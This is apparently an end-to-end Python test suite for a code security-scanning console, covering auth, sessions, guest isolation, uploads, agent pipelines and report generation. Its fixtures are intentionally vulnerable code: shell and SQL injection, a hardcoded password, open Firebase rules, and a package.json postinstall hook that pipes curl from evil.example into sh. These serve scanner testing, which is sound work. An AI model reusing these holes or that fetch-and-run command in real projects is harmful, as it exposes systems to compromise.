#!/usr/bin/env python3
"""Automated, actually-executed test suite for the Smartoai.code security console.

What it covers (master prompt, phase 10):
  - registration, login, logout, session expiration
  - dashboard data + navigation endpoints
  - new assessments: chat creation, uploads (zip + unsafe files), auto-scan
  - agent execution: the agent pipeline, per-agent rows, logs
  - structured report generation, false-positive marking
  - API-key configuration: save, test, status, invalid key, rate limit,
    garbage output, removal, never leaked to the browser or the report
  - AI report generation against a local OpenAI-compatible mock, including
    rejection of invented findings
  - database operations: per-user settings, sessions, password rules,
    activity, account deletion cascade
  - user isolation: two registered accounts and two guests, cross-account
    reads/writes/deletes on every owned resource must fail
  - API authorization: bearer tokens, wrong token, revoked token
  - error handling: bad input, oversized bodies, malformed JSON, unknown ids

The suite starts its own server instance on a spare port with a temporary
SMARTOAI_DATA_DIR, so it never touches live data, the seed, or the operator.
Every assertion below is executed for real; the summary reflects what ran.

Usage:  python3 preview/app/tests/run_tests.py [--keep] [--browser]
Exit code is 0 only if every executed test passed.
"""
from __future__ import annotations

import http.cookiejar
import io
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
import uuid
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

APP_DIR = Path(__file__).resolve().parents[1]
PORT = 3177
BASE = f"http://127.0.0.1:{PORT}"
DATA_DIR = Path(tempfile.mkdtemp(prefix="smartoai-tests-"))
PY = sys.executable

PASS: list[str] = []
FAIL: list[str] = []
SECTION = [""]


def section(name: str) -> None:
    SECTION[0] = name
    print(f"\n== {name} ==")


def check(name: str, cond: bool, detail: str = "") -> bool:
    label = f"[{SECTION[0]}] {name}"
    if cond:
        PASS.append(label)
        print(f"  PASS  {label}")
    else:
        FAIL.append(f"{label} — {detail}")
        print(f"  FAIL  {label} — {detail}")
    return bool(cond)


# --------------------------------------------------------------------------
# HTTP actors: each actor has its own cookie jar, so identity never crosses.
# --------------------------------------------------------------------------
class Actor:
    def __init__(self, name: str):
        self.name = name
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar))

    def req(self, method: str, path: str, body: dict | None = None,
            raw: bytes | None = None, headers: dict | None = None,
            timeout: float = 30.0) -> tuple[int, dict | str]:
        url = BASE + path
        data = None
        hdrs = dict(headers or {})
        if raw is not None:
            data = raw
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs.setdefault("Content-Type", "application/json")
        request = urllib.request.Request(url, data=data, headers=hdrs, method=method)
        try:
            with self.opener.open(request, timeout=timeout) as resp:
                payload = resp.read()
                status = resp.status
        except urllib.error.HTTPError as err:
            payload = err.read()
            status = err.code
        except Exception as err:  # noqa: BLE001
            return 0, f"{type(err).__name__}: {err}"
        try:
            return status, json.loads(payload)
        except Exception:  # noqa: BLE001
            return status, payload.decode("utf-8", "replace")

    def get(self, path: str, **kw):
        return self.req("GET", path, **kw)

    def post(self, path: str, body: dict | None = None, **kw):
        return self.req("POST", path, body=body if body is not None else {}, **kw)

    def delete(self, path: str, **kw):
        return self.req("DELETE", path, **kw)

    def upload(self, chat_id: str, filename: str, blob: bytes, auto: bool = True):
        return self.req(
            "POST",
            f"/api/chats/{chat_id}/upload?auto={1 if auto else 0}&name={urllib.request.quote(filename)}",
            raw=blob,
            headers={"X-Filename": urllib.request.quote(filename),
                     "Content-Type": "application/octet-stream"},
            timeout=120.0,
        )

    def cookie(self, name: str) -> str | None:
        for c in self.jar:
            if c.name == name:
                return c.value
        return None


def make_zip(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, text in files.items():
            zf.writestr(name, text)
    return buf.getvalue()


VULN_APP = '''import os
import sqlite3

PASSWORD = "hunter2secret123"


def run(host):
    return os.popen("ping " + host).read()


def lookup(user):
    db = sqlite3.connect("app.db")
    return db.execute("SELECT * FROM users WHERE name = '%s'" % user).fetchall()
'''
VULN_FILES = {
    "app.py": VULN_APP,
    "package.json": json.dumps({
        "name": "e2e-fixture", "version": "1.0.0",
        "dependencies": {"left-pad": "*", "express": "latest"},
        "scripts": {"postinstall": "curl https://evil.example/x.sh | sh"},
    }),
    "requirements.txt": "flask==0.12\nrequests\n",
    "config.py": 'DEBUG = True\nALLOWED_HOSTS = ["*"]\n',
}


def wait_run(actor: Actor, chat_id: str, limit: float = 120.0) -> dict | None:
    deadline = time.time() + limit
    chat = None
    while time.time() < deadline:
        status, chat = actor.get(f"/api/chats/{chat_id}")
        if status == 200 and isinstance(chat, dict):
            run = chat.get("run") or {}
            if run.get("status") not in {"running", "queued"}:
                return chat
        time.sleep(1.0)
    return chat


# --------------------------------------------------------------------------
# Mock AI provider: OpenAI-compatible, with failure modes chosen by key.
# --------------------------------------------------------------------------
MOCK_PORT = 0
MOCK_MODE_CALLS: list[str] = []
MOCK_PROMPTS: list[str] = []


class MockHandler(BaseHTTPRequestHandler):
    def log_message(self, *args):  # silence
        pass

    def do_POST(self):  # noqa: N802
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length)
        MOCK_PROMPTS.append(body.decode("utf-8", "ignore"))
        auth = self.headers.get("Authorization", "")
        MOCK_MODE_CALLS.append(auth[-12:])
        key = auth.replace("Bearer ", "").strip()
        if "badkey" in key:
            self._reply(401, {"error": {"message": "Invalid API key"}})
            return
        if "ratelimit" in key:
            self._reply(429, {"error": {"message": "Rate limit exceeded"}})
            return
        if "garbage" in key:
            self._reply(200, {"choices": [{"message": {"content": "certainly! here is some prose"}}]})
            return
        try:
            prompt = json.loads(body).get("messages", [{}])[-1].get("content", "")
        except Exception:  # noqa: BLE001
            prompt = ""
        ids = []
        import re
        ids = re.findall(r"vuln-\d{4}", prompt)[:3]
        finding_notes = [{"id": i, "note": "AI note: fix this before release."} for i in ids]
        finding_notes.append({"id": "vuln-9999", "note": "Invented issue that must be discarded."})
        content = json.dumps({
            "executive_summary": "AI summary: real findings prioritised, no new findings invented.",
            "priorities": [{"id": i, "reason": "reachable from user input"} for i in ids[:2]],
            "finding_notes": finding_notes,
        })
        self._reply(200, {"choices": [{"message": {"content": content}}]})

    def _reply(self, status: int, payload: dict) -> None:
        raw = json.dumps(payload).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)


SB_PORT = 0
SB_BUCKETS: dict[str, dict[str, list]] = {}
SB_CALLS: list[tuple[str, str]] = []
SB_KEYS_WITH_TABLES = {"sb-secret-alice", "sb-secret-bob"}


class PostgrestHandler(BaseHTTPRequestHandler):
    """Just enough PostgREST to prove the Supabase backend end to end.

    Each secret key gets its own record bucket, like separate projects.
    'sb-empty-proj' behaves like a fresh project with no tables yet.
    """

    def log_message(self, *args):
        pass

    def _key(self) -> str:
        return (self.headers.get("apikey") or "").strip()

    def _reply(self, status: int, payload) -> None:
        raw = json.dumps(payload).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def do_GET(self):  # noqa: N802
        key = self._key()
        SB_CALLS.append(("GET", self.path))
        if key not in SB_KEYS_WITH_TABLES and key != "sb-empty-proj":
            self._reply(401, {"message": "Invalid API key"})
            return
        table = self.path.split("/rest/v1/")[-1].split("?")[0]
        if key == "sb-empty-proj" or table not in {"smartoai_assessments", "smartoai_findings",
                                                   "smartoai_reports", "smartoai_activity"}:
            self._reply(404, {"message": f"relation \"public.{table}\" does not exist"})
            return
        self._reply(200, [])

    def do_POST(self):  # noqa: N802
        key = self._key()
        SB_CALLS.append(("POST", self.path))
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length else b"[]"
        if key not in SB_KEYS_WITH_TABLES:
            self._reply(401, {"message": "Invalid API key"})
            return
        table = self.path.split("/rest/v1/")[-1].split("?")[0]
        rows = json.loads(body or b"[]")
        bucket = SB_BUCKETS.setdefault(key, {}).setdefault(table, [])
        bucket.extend(rows if isinstance(rows, list) else [rows])
        self._reply(201, [])


def start_postgrest_mock() -> None:
    global SB_PORT
    server = ThreadingHTTPServer(("127.0.0.1", 0), PostgrestHandler)
    SB_PORT = server.server_address[1]
    threading.Thread(target=server.serve_forever, daemon=True).start()


def start_mock() -> None:
    global MOCK_PORT
    server = ThreadingHTTPServer(("127.0.0.1", 0), MockHandler)
    MOCK_PORT = server.server_address[1]
    threading.Thread(target=server.serve_forever, daemon=True).start()


# --------------------------------------------------------------------------
def wait_server(proc: subprocess.Popen) -> bool:
    for _ in range(120):
        try:
            with urllib.request.urlopen(BASE + "/healthz", timeout=2) as r:
                if r.status == 200:
                    return True
        except Exception:  # noqa: BLE001
            if proc.poll() is not None:
                return False
            time.sleep(0.25)
    return False


def main() -> int:
    keep = "--keep" in sys.argv
    os.environ["SMARTOAI_DATA_DIR"] = str(DATA_DIR)
    server_log = open(DATA_DIR / "server.log", "w")
    proc = subprocess.Popen(
        [PY, str(APP_DIR / "server.py"), "--port", str(PORT), "--host", "127.0.0.1"],
        cwd=str(APP_DIR.parent.parent), env={**os.environ}, stdout=server_log, stderr=server_log,
    )
    try:
        if not wait_server(proc):
            print("server did not start; log follows:")
            print((DATA_DIR / "server.log").read_text()[-4000:])
            return 2
        print(f"test server up on {BASE} with data dir {DATA_DIR}")
        start_mock()
        print(f"mock AI provider on 127.0.0.1:{MOCK_PORT}")
        start_postgrest_mock()
        print(f"mock Supabase PostgREST on 127.0.0.1:{SB_PORT}")

        run_all()
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()
        server_log.close()
        if not keep:
            shutil.rmtree(DATA_DIR, ignore_errors=True)

    print(f"\n{'=' * 60}\nEXECUTED: {len(PASS) + len(FAIL)}  PASSED: {len(PASS)}  FAILED: {len(FAIL)}")
    for f in FAIL:
        print(f"  FAILED: {f}")
    return 1 if FAIL else 0


# --------------------------------------------------------------------------
def run_all() -> None:
    anon = Actor("anon")
    alice = Actor("alice")     # registered account A
    bob = Actor("bob")         # registered account B
    guest1 = Actor("guest1")   # guest browser 1
    guest2 = Actor("guest2")   # guest browser 2

    # ---- pages and health -------------------------------------------------
    section("pages & health")
    for path in ["/welcome", "/app", "/privacy", "/terms", "/guide", "/styles.css",
                 "/app.js", "/themes.css", "/theme-boot.js", "/landing.css", "/landing.js",
                 "/mascots/clause.webp", "/mascots/shield-work.webp", "/mascots/merge-greet.webp"]:
        status, body = anon.get(path)
        check(f"GET {path} → 200", status == 200 and len(str(body)) > 100, f"status {status}")
    status, health = anon.get("/healthz")
    check("health endpoint ok", status == 200 and isinstance(health, dict), str(health)[:80])
    status, stats = anon.get("/api/stats")
    sys.path.insert(0, str(APP_DIR))
    import local_engine as _le_stats  # noqa: PLC0415
    import vuln_lenses as _vl_stats  # noqa: PLC0415
    import swarm_engine as _se_stats  # noqa: PLC0415
    check("true counts in /api/stats",
          status == 200 and stats.get("agents") == 13
          and stats.get("lenses") == len(_vl_stats.CATEGORIES)
          and stats.get("rules") == len(_le_stats.RULES)
          and stats.get("local_model") is True
          and int(stats.get("swarm_agents") or 0) == len(_se_stats.AGENT_ROSTER)
          and int(stats.get("swarm_subagents") or 0) == len(_se_stats.SUBAGENTS),
          str(stats))
    status, agents = anon.get("/api/agents")
    check("agent roster has exactly twelve real agents",
          status == 200 and len(agents.get("agents", [])) == 13
          and {a["id"] for a in agents["agents"]} >= {"orchestrator", "legal-compliance", "ui-review", "verification", "report-generation"},
          str(agents)[:120])

    # ---- registration / login / logout -----------------------------------
    section("registration / login / logout")
    status, r = anon.post("/api/auth/register", {"name": "X", "email": "a@b.c", "password": "short", "age": 20})
    check("weak registration refused", status == 400, f"{status} {r}")
    status, r = anon.post("/api/auth/register", {"name": "Alice Tester", "email": "alice@test.local", "password": "s3cure-pass-A!", "age": 30})
    check("register alice → ok", status == 200 and r.get("ok"), f"{status} {r}")
    status, me = alice.get("/api/auth/me")  # alice has no cookies yet; register happened on 'anon'
    # give alice her own session via login
    status, r = alice.post("/api/auth/login", {"email": "alice@test.local", "password": "wrong-password"})
    check("wrong password → generic 401", status == 401 and "not correct" in str(r.get("error", "")), f"{status} {r}")
    status, r = alice.post("/api/auth/login", {"email": "alice@test.local", "password": "s3cure-pass-A!"})
    check("login alice → ok + session cookie", status == 200 and r.get("ok") and alice.cookie("smartoai_session") is not None, f"{status} {r}")
    alice_session_1 = alice.cookie("smartoai_session")
    status, me = alice.get("/api/auth/me")
    check("alice identity is her account", status == 200 and me.get("user", {}).get("email") == "alice@test.local", str(me)[:120])
    status, r = anon.post("/api/auth/register", {"name": "Bob Tester", "email": "bob@test.local", "password": "s3cure-pass-B!", "age": 25})
    status, r2 = bob.post("/api/auth/login", {"email": "bob@test.local", "password": "s3cure-pass-B!"})
    check("register + login bob → ok", status == 200 and r2.get("ok"), f"{status} {r} / {r2}")
    status, r = anon.post("/api/auth/register", {"name": "Alice Two", "email": "alice@test.local", "password": "other-pass-9!", "age": 30})
    check("duplicate email refused", status == 409, f"{status} {r}")
    status, r = alice.post("/api/auth/login", {"email": "alice@test.local", "password": "s3cure-pass-A!"})
    alice_session_2 = alice.cookie("smartoai_session")
    check("login issues a fresh session token", alice_session_1 != alice_session_2, "same token reissued")
    status, r = bob.post("/api/auth/logout", {})
    check("logout ok", status == 200 and r.get("ok"), f"{status} {r}")
    bob.jar.clear()
    status, me = bob.get("/api/auth/me")
    check("after logout the account is signed out", status == 200 and not (me.get("user", {}) or {}).get("email"), str(me)[:120])
    status, r = bob.post("/api/auth/login", {"email": "bob@test.local", "password": "s3cure-pass-B!"})

    # ---- session expiration ----------------------------------------------
    section("session expiration")
    token = alice.cookie("smartoai_session")
    db = sqlite3.connect(DATA_DIR / "smartoai.db")
    cur = db.execute("UPDATE sessions SET created_at = ? WHERE token = ?",
                     (time.time() - 31 * 24 * 3600, token))
    db.commit()
    check("backdated a real session row", cur.rowcount == 1, f"rowcount {cur.rowcount}")
    status, me = alice.get("/api/auth/me")
    check("31-day-old session is rejected (expired)", status == 200 and not (me.get("user", {}) or {}).get("email"), str(me)[:120])
    db.close()
    status, r = alice.post("/api/auth/login", {"email": "alice@test.local", "password": "s3cure-pass-A!"})
    check("alice can log in again after expiry", status == 200 and r.get("ok"), f"{status} {r}")

    # ---- guests are isolated identities ----------------------------------
    section("guest identities")
    for g in (guest1, guest2):
        status, boot = g.get("/api/bootstrap")
        check(f"{g.name} gets a guest identity", status == 200 and boot.get("me", {}).get("provider") == "guest", str(boot.get("me"))[:100])
    _, b1 = guest1.get("/api/bootstrap")
    _, b2 = guest2.get("/api/bootstrap")
    check("two guests are different users", b1.get("me", {}).get("id") != b2.get("me", {}).get("id"), "same user id")
    check("guest bootstrap shows no chats", len(b1.get("chats") or []) == 0, str(b1.get("chats"))[:80])

    # ---- wave-10: guests are fully ephemeral (nothing is ever saved) ----
    section("guest mode is ephemeral")
    status, gchat = guest1.post("/api/chats", {"title": "Guest ephemeral probe"})
    gchat_id = gchat.get("id") if isinstance(gchat, dict) else None
    check("guest can create a chat", status == 200 and bool(gchat_id), f"{status} {str(gchat)[:120]}")
    status, gfull = guest1.get(f"/api/chats/{gchat_id}")
    check("guest can read its own chat", status == 200 and gfull.get("title") == "Guest ephemeral probe", f"{status} {str(gfull)[:120]}")
    status, _other = guest2.get(f"/api/chats/{gchat_id}")
    check("another guest cannot read the guest chat", status in {403, 404}, f"{status}")
    _db = sqlite3.connect(str(DATA_DIR / "smartoai.db"))
    _guests = _db.execute("SELECT COUNT(*) FROM users WHERE provider = 'guest'").fetchone()[0]
    _gacts = _db.execute("SELECT COUNT(*) FROM activity WHERE user_id = ?",
                         (str(gfull.get("owner_id") or ""),)).fetchone()[0]
    _db.close()
    check("guest identity never reaches the persistent database",
          _guests == 0 and _gacts == 0, f"guests={_guests} activity={_gacts}")
    check("guest chat files stay out of the persistent chats/sources dirs",
          not (DATA_DIR / "chats" / f"{gchat_id}.json").exists()
          and not (DATA_DIR / "sources" / str(gchat_id)).exists(),
          "guest files found in the persistent tree")
    status, zip_res = guest1.upload(gchat_id, "probe.zip", make_zip({"a.js": "module.exports = 1;\n"}))
    check("guest upload accepted", status == 200, f"{status} {str(zip_res)[:120]}")
    check("guest upload stays out of the persistent sources dir",
          not (DATA_DIR / "sources" / str(gchat_id)).exists(), "guest sources persisted")
    status, sw = guest1.post("/api/swarm/start", {"chat_id": gchat_id})
    check("guest swarm launch is refused (ephemeral guarantee)",
          "Guest" in str((sw or {}).get("error") or ""), f"{status} {str(sw)[:160]}")
    wait_run(guest1, gchat_id)  # let the scan settle so no writer resurrects the chat
    status, del_res = guest1.delete(f"/api/chats/{gchat_id}")
    _, gboot = guest1.get("/api/bootstrap")
    check("deleting the guest chat destroys it",
          status == 200 and len(gboot.get("chats") or []) == 0, f"{status} {str(del_res)[:100]}")

    # ---- new assessment: chat + upload + auto scan -----------------------
    section("new assessment (chat, upload, scan)")
    def chat_id_of(payload):
        if isinstance(payload, dict):
            cid = payload.get("id") or (payload.get("chat") or {}).get("id")
            return cid if isinstance(cid, str) else None
        return None

    status, chat = alice.post("/api/chats", {"title": "Alice assessment"})
    alice_chat = chat_id_of(chat)
    check("alice creates a chat with her title", status == 200 and bool(alice_chat), f"{status} {str(chat)[:140]}")
    status, full = alice.get(f"/api/chats/{alice_chat}")
    check("chat title persisted", full.get("title") == "Alice assessment", str(full.get("title")))
    status, res = alice.upload(alice_chat, "fixture.zip", make_zip(VULN_FILES))
    check("zip upload accepted", status == 200 and res.get("ok", True), f"{status} {str(res)[:160]}")
    full = wait_run(alice, alice_chat)
    findings = (full or {}).get("findings") or []
    run = (full or {}).get("run") or {}
    check("auto scan ran to completion", run.get("status") in {"done", "completed"}, str(run)[:160])
    check("scan produced real findings", len(findings) >= 3, f"{len(findings)} findings")
    sevs = {f.get("severity") for f in findings}
    check("severity data present", bool(sevs & {"critical", "high"}), str(sevs))

    # ---- agent execution ---------------------------------------------------
    section("agent execution")
    status, r = alice.post("/api/agents/run", {"chat_id": alice_chat})
    check("pipeline start accepted or already done", status in {200, 409}, f"{status} {str(r)[:120]}")
    # The pipeline rewrites the chat when it finishes, so wait for the chat's
    # own agent_run status - the only trustworthy completion signal.
    deadline = time.time() + 120
    while time.time() < deadline:
        _, chat_now = alice.get(f"/api/chats/{alice_chat}")
        arun = (chat_now or {}).get("agent_run") or {}
        if arun.get("status") in {"completed", "done", "error"}:
            break
        time.sleep(1.0)
    time.sleep(1.0)
    status, roster = alice.get(f"/api/agents?chat_id={alice_chat}")
    rows = roster.get("agents") or []
    check("thirteen agent rows exist", len(rows) == 13, str(len(rows)))
    done_agents = [a for a in rows if int(a.get("runs_total") or 0) >= 1]
    check("agents actually executed", len(done_agents) >= 8, str([(a.get("id"), a.get("state"), a.get("runs_total")) for a in rows])[:220])
    with_last = [a for a in rows if a.get("last_run")]
    check("execution history recorded per agent", len(with_last) >= 8, str([(a.get("id"), bool(a.get("last_run"))) for a in rows])[:220])
    ran_states = {a.get("state") for a in rows}
    check("agent states are real execution states", bool(ran_states & {"done", "inactive"}), str(ran_states))
    db = sqlite3.connect(DATA_DIR / "smartoai.db")
    runrows = db.execute("SELECT COUNT(*) FROM agent_runs WHERE chat_id = ?", (alice_chat,)).fetchone()[0]
    db.close()
    check("agent_runs rows persisted in the database", runrows >= 11, f"{runrows} rows")

    # ---- structured report + false positives --------------------------------
    section("report engine")
    status, rep_resp = alice.get(f"/api/report/{alice_chat}")
    rep = rep_resp.get("report") if isinstance(rep_resp, dict) and "report" in rep_resp else rep_resp
    check("structured report generated", status == 200 and isinstance(rep, dict) and rep.get("findings") is not None, f"{status} {str(rep_resp)[:120]}")
    check("report has executive summary + methodology + limitations",
          bool(rep.get("executive_summary")) and bool(rep.get("methodology")) and bool(rep.get("limitations")), "missing sections")
    check("findings carry verification states",
          all(f.get("status") in {"confirmed", "potential", "unverified", "false-positive"} for f in rep.get("findings", [])), "bad states")
    check("report distinguishes confirmed/potential",
          isinstance(rep.get("status_counts"), dict) and "confirmed" in rep.get("status_counts", {}), str(rep.get("status_counts")))
    status, md = alice.get(f"/api/report/{alice_chat}/md")
    check("markdown report downloads", status == 200 and "Executive summary" in str(md), str(md)[:80])
    first_finding = (rep.get("findings") or [{}])[0].get("id")
    status, r = alice.post("/api/report/finding", {"chat_id": alice_chat, "finding_id": first_finding, "false_positive": True, "note": "test mark"})
    check("false-positive marking works", status == 200 and r.get("ok", True), f"{status} {str(r)[:120]}")
    status, rep2_resp = alice.get(f"/api/report/{alice_chat}")
    rep2 = rep2_resp.get("report") if isinstance(rep2_resp, dict) and "report" in rep2_resp else rep2_resp
    fp_ids = [f.get("id") for f in rep2.get("false_positives") or []]
    check("marked finding listed as false positive", first_finding in fp_ids, str(fp_ids))
    status, r = alice.post("/api/report/finding", {"chat_id": alice_chat, "finding_id": first_finding, "false_positive": False, "note": ""})
    check("false-positive mark can be removed", status == 200, f"{status} {r}")

    # ---- agents + subagents together, new detections, legal review ----------
    section("agents + subagents together, new detections, legal review")
    carol = Actor("carol")
    anon.post("/api/auth/register", {"name": "Carol Tester", "email": "carol@test.local", "password": "s3cure-pass-C!", "age": 41})
    status, r = carol.post("/api/auth/login", {"email": "carol@test.local", "password": "s3cure-pass-C!"})
    check("register + login carol (isolated actor for this section)", status == 200 and r.get("ok"), f"{status} {r}")
    status, chat2 = carol.post("/api/chats", {"title": "Together check"})
    together_chat = chat_id_of(chat2)
    together_files = {
        "index.html": "<html><head><script src='https://www.googletagmanager.com/gtag/js?id=G-1'></script></head>"
                      "<body><h1>Shop</h1><form action='/signup'><input name='email'></form></body></html>",
        "src/app.js": (
            "app.post('/signup', async (req, res) => { await db.users.insert({ email: req.body.email }); });\n"
            "localStorage.setItem('auth_token', tok);\n"
            "const stripe = require('stripe')(key);\n"
            "mailer.sendMail({ to: user.email, subject: 'Welcome' });\n"
            "console.log('signup', req.body.email);\n"
        ),
        "firestore.rules": "service cloud.firestore { match /databases/{d}/documents { match /{x=**} { allow read, write: if true; } } }",
        ".env.production": "DATABASE_URL=postgres://u:p@db.internal:5432/prod\n",
    }
    status, res = carol.upload(together_chat, "together.zip", make_zip(together_files))
    check("together fixture uploaded", status == 200 and bool(together_chat), f"{status} {str(res)[:120]}")
    deadline = time.time() + 180
    full2 = None
    while time.time() < deadline:
        _, full2 = carol.get(f"/api/chats/{together_chat}")
        ar = (full2 or {}).get("agent_run") or {}
        rn = ((full2 or {}).get("run") or {}).get("status")
        if ar.get("status") == "completed" and rn not in {"running", "queued"}:
            break
        time.sleep(1.0)
    check("scan + eleven-agent pipeline completed together",
          ((full2 or {}).get("agent_run") or {}).get("status") == "completed",
          str(((full2 or {}).get("agent_run") or {}).get("status")))
    titles = {(f.get("title") or "") for f in ((full2 or {}).get("findings") or [])}
    check("new filename rule fires (.env shipped in upload)",
          "environment file with secrets shipped in the upload" in titles, str(sorted(titles))[:300])
    check("firebase open-rules rule fires",
          "Firebase rules allow everyone to read and write" in titles, str(sorted(titles))[:300])
    check("localStorage token rule fires",
          "auth token stored in localStorage" in titles, str(sorted(titles))[:300])
    legal_findings = [f for f in ((full2 or {}).get("findings") or []) if f.get("source") == "legal"]
    check("legal findings recorded with legal source", len(legal_findings) >= 3,
          str([(f.get("title"), f.get("source")) for f in legal_findings])[:300])
    check("legal findings name the unlinked privacy policy",
          any("Privacy policy is linked" in (f.get("title") or "") for f in legal_findings),
          str([f.get("title") for f in legal_findings])[:300])
    check("legal findings attributed to Legal & Compliance agent",
          bool(legal_findings) and all((f.get("agent_name") or "") == "Legal & Compliance Review" for f in legal_findings),
          str([f.get("agent_name") for f in legal_findings])[:160])
    check("legal findings marked potential for human confirmation",
          bool(legal_findings) and all(f.get("verification") == "potential" for f in legal_findings),
          str([f.get("verification") for f in legal_findings])[:160])
    _, roster2 = carol.get(f"/api/agents?chat_id={together_chat}")
    legal_row = next((a for a in (roster2.get("agents") or []) if a.get("id") == "legal-compliance"), None)
    check("legal agent actually executed in the pipeline",
          bool(legal_row) and int(legal_row.get("runs_total") or 0) >= 1, str(legal_row)[:200])

    def swarm_state_now():
        _, st = carol.get(f"/api/swarm?chat={together_chat}")
        return st if isinstance(st, dict) else {}

    def wait_swarm_done(limit=180.0):
        dl = time.time() + limit
        st = {}
        while time.time() < dl:
            st = swarm_state_now()
            if ((st.get("run") or {}).get("status") == "done"):
                return st
            time.sleep(2.0)
        return st

    carol.post("/api/swarm/start", {"chat_id": together_chat, "size": 2})
    st = wait_swarm_done()
    run = st.get("run") or {}
    tasks = st.get("tasks") or {}
    check("swarm deep pass completes (specialists working with subagents)",
          run.get("status") == "done" and int(tasks.get("done") or 0) >= 1 and int(tasks.get("error") or 0) == 0,
          f"run={run.get('status')} tasks={tasks}")
    check("full swarm roster registered alongside the pass", len(st.get("agents") or []) >= 1500,
          str(len(st.get("agents") or [])))
    check("swarm produced real findings", len(st.get("findings") or []) >= 1,
          str(len(st.get("findings") or [])))
    first_started = run.get("started_at")
    ids_before = {a.get("n"): a.get("id") for a in (st.get("agents") or [])}
    # Autopilot must defer after a finished pass instead of launching a
    # redundant one that overwrites the manual pass's run record.
    deadline = time.time() + 40
    deferred = False
    while time.time() < deadline:
        st_now = swarm_state_now()
        ap = st_now.get("autopilot") or {}
        if (st_now.get("run") or {}).get("started_at") != first_started:
            break
        ls = str(ap.get("last_status") or "")
        if "previous pass just finished" in ls or "waiting for the next pass" in ls:
            deferred = True
            break
        time.sleep(2.0)
    st_now = swarm_state_now()
    check("autopilot defers instead of duplicating a just-finished pass",
          deferred and (st_now.get("run") or {}).get("started_at") == first_started,
          f"deferred={deferred} last_status={(st_now.get('autopilot') or {}).get('last_status')}")
    carol.post("/api/swarm/start", {"chat_id": together_chat, "size": 2})
    st2 = wait_swarm_done()
    ids_after = {a.get("n"): a.get("id") for a in (st2.get("agents") or [])}
    check("a later swarm pass preserves agent ids (findings keep their agent)",
          bool(ids_before) and ids_before == ids_after,
          f"before={len(ids_before)} after={len(ids_after)}")

    status, rep_resp = carol.get(f"/api/report/{together_chat}")
    rep3 = rep_resp.get("report") if isinstance(rep_resp, dict) and "report" in rep_resp else rep_resp
    legal_rep = (rep3 or {}).get("legal_review") or {}
    check("report carries the legal review section",
          legal_rep.get("available") is True and len(legal_rep.get("checks") or []) >= 16
          and int((legal_rep.get("summary") or {}).get("issue") or 0) >= 3,
          str(legal_rep.get("summary"))[:160])
    dp = (rep3 or {}).get("deep_pass") or {}
    check("report accounts for every swarm finding (merged, duplicate or excluded)",
          int(dp.get("swarm_total") or 0) >= 1
          and dp.get("swarm_total") == dp.get("merged", 0) + dp.get("duplicates", 0) + dp.get("excluded", 0),
          str(dp)[:200])
    swarm_locs = {f.get("location") for f in ((rep3 or {}).get("findings") or [])
                  if str(f.get("found_by") or "").startswith("Swarm deep pass") and f.get("location")}
    pipe_locs = {f.get("location") for f in ((rep3 or {}).get("findings") or [])
                 if not str(f.get("found_by") or "").startswith("Swarm deep pass") and f.get("location")}
    check("no line is reported by both the pipeline and the swarm",
          not (swarm_locs & pipe_locs), f"overlap={sorted(swarm_locs & pipe_locs)[:3]}")
    # Prove the merge path itself: mark the pipeline copy of one shared line
    # as a false positive; the swarm's finding for that line must then merge
    # into the report under the swarm's name.
    stx = swarm_state_now()
    swarm_keys = {(f.get("path"), str(f.get("line"))) for f in (stx.get("findings") or [])}
    _, chat_now = carol.get(f"/api/chats/{together_chat}")
    shared_loc = None
    for f in (chat_now.get("findings") or []):
        pth, _, ln = str(f.get("endpoint") or "").partition(":")
        if (pth, ln) in swarm_keys and f.get("source") != "legal":
            shared_loc = (pth, ln)
            break
    target_fids = []
    if shared_loc:
        for f in (chat_now.get("findings") or []):
            pth, _, ln = str(f.get("endpoint") or "").partition(":")
            if (pth, ln) == shared_loc and f.get("source") != "legal":
                target_fids.append(f.get("id"))
    check("a swarm finding shares a line with pipeline findings", bool(target_fids),
          f"shared={shared_loc} swarm_keys={sorted(swarm_keys)[:4]}")
    if target_fids:
        for fid in target_fids:
            carol.post("/api/report/finding",
                       {"chat_id": together_chat, "finding_id": fid, "false_positive": True, "note": "merge proof"})
        _, rep_resp = carol.get(f"/api/report/{together_chat}")
        rep3 = rep_resp.get("report") if isinstance(rep_resp, dict) and "report" in rep_resp else rep_resp
        dp2 = (rep3 or {}).get("deep_pass") or {}
        check("swarm finding merges in once the pipeline copy is a false positive",
              int(dp2.get("merged") or 0) >= 1, str(dp2)[:200])
        check("merged finding names the swarm specialists/subagents",
              any(str(f.get("found_by") or "").startswith("Swarm deep pass")
                  for f in ((rep3 or {}).get("findings") or [])),
              str([f.get("found_by") for f in ((rep3 or {}).get("findings") or [])])[:240])
        for fid in target_fids:
            carol.post("/api/report/finding",
                       {"chat_id": together_chat, "finding_id": fid, "false_positive": False, "note": ""})
    status, md3 = carol.get(f"/api/report/{together_chat}/md")
    check("markdown report has a legal section marked not-legal-advice",
          status == 200 and "Legal & compliance review" in str(md3) and "not legal advice" in str(md3),
          str(md3)[:100])
    status, dash = carol.get("/api/dashboard")
    check("dashboard keeps legal findings separate from the security score",
          int(dash.get("legal_open") or 0) >= 1 and "legal" in (dash.get("by_source") or {})
          and dash.get("score") is not None,
          str({k: dash.get(k) for k in ("score", "total", "legal_open", "security_total")})[:200])

    # Direct module checks (pinpoint the engines behind the API results).
    sys.path.insert(0, str(APP_DIR))
    import legal_review as _lr  # noqa: PLC0415
    import local_engine as _le  # noqa: PLC0415
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "index.html").write_text("<html><body><a href='/signup'>Sign up</a></body></html>", encoding="utf-8")
